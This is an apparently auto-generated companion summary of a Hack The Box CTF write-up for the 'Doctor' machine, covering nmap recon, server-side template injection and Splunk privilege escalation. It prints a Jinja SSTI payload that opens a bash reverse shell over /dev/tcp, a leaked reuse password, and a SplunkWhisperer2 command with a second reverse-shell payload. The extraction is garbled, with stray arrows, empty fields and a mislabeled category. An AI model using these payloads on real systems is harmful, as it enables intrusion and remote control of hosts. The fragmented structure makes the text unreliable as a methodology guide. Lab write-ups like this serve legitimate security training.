# Doctor - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-92B2F8D2CA537BAF`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Doctor/doctor-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Doctor/doctor-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Doctor - Write-up.

## Concept

Reproduce the documented solution for Doctor - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Doctor - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port and service scan with nmap:
- There is a HTML comment:
- Let’s directly try a simple RCE to get a reverse shell:
- :

## Tools

nmap, curl, python, git

## Phases

### recon: Port and service scan with nmap:

→ , → ,

```bash
Nmap scan report for {target_ip}
Host is up (0.056s latency).
Not shown: 65532 filtered ports
PORT
STATE SERVICE VERSION
22/tcp
open ssh
OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|
3072 59:4d:4e:c2:d8:cf:da:9d:a8:c8:d0:fd:99:a8:46:17 (RSA)
|
256 7f:f3:dc:fb:2d:af:cb:ff:99:34:ac:e0:f8:00:1e:47 (ECDSA)
|_ 256 53:0e:96:6b:9c:e9:c1:a1:70:51:6c:2d:ce:7b:43:e8 (ED25519)
80/tcp
open http
Apache httpd 2.4.41 ((Ubuntu))
| http-methods:
|_ Supported Methods: POST OPTIONS HEAD GET
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Doctor
8089/tcp open ssl/http Splunkd httpd
| http-methods:
|_ Supported Methods: GET HEAD OPTIONS
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Splunkd
|_http-title: splunkd
| ssl-cert: Subject: commonName=SplunkServerDefaultCert/organizationName=SplunkUser
| Issuer:
commonName=SplunkCommonCA/organizationName=Splunk/stateOrProvinceName=CA/countryName=US
```

**Expected:** # Nmap 7.91 scan initiated Sun Feb 14 19:31:04 2021 as: nmap -sSVC -p- -v -oA nmap_scan
{target_ip}
...
| Public Key type: rsa

### analysis: There is a HTML comment:

→ ,

**Expected:** Archive-->

### exploitation: Let’s directly try a simple RCE to get a reverse shell:

, →

**Expected:** {{config.__class__.
__init__
.__globals__[
'os'
].popen(
'/bin/bash -c "/bin/bash -i >&
/dev/tcp/{target_ip}/9999 0>&1"'
).read()}}

### analysis: :

, →

**Expected:** web@doctor:~$ grep -r password /var/logs
...
/var/log/apache2/backup:{target_ip} - - [05/Sep/2020:11:17:34 +2000] "POST
/reset_password?email=Guitar123" 500 453 "http://doctor.htb/reset_password"
...
...

### analysis: • credentials, guessing again, shaun creds are re-used for the splunk agent (totally realistic)

→ ,

**Expected:** $ ps -ef f | grep splunk
root
1141
1 0 21:19 ?
Sl
0:01 splunkd -p 8089 start
root
1143
1141 0 21:19 ?
Ss
0:00 \_ [splunkd pid=1141] splunkd -p 8089
start [process-runner]

### exploitation: Let’s exploit the guesbox now:

→ , → ,

**Expected:** $ git clone https://github.com/cnotin/SplunkWhisperer2
$ cd SplunkWhisperer2/PySplunkWhispherer2/
$ python PySplunkWhisperer2_remote.py --host {target_ip} --lhost {target_ip} --username
shaun --password Guitar123 --payload '/bin/bash -c "/bin/bash -i >&
...
/dev/tcp/{target_ip}/8888 0>&1"'

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Doctor/doctor-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Doctor/doctor-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
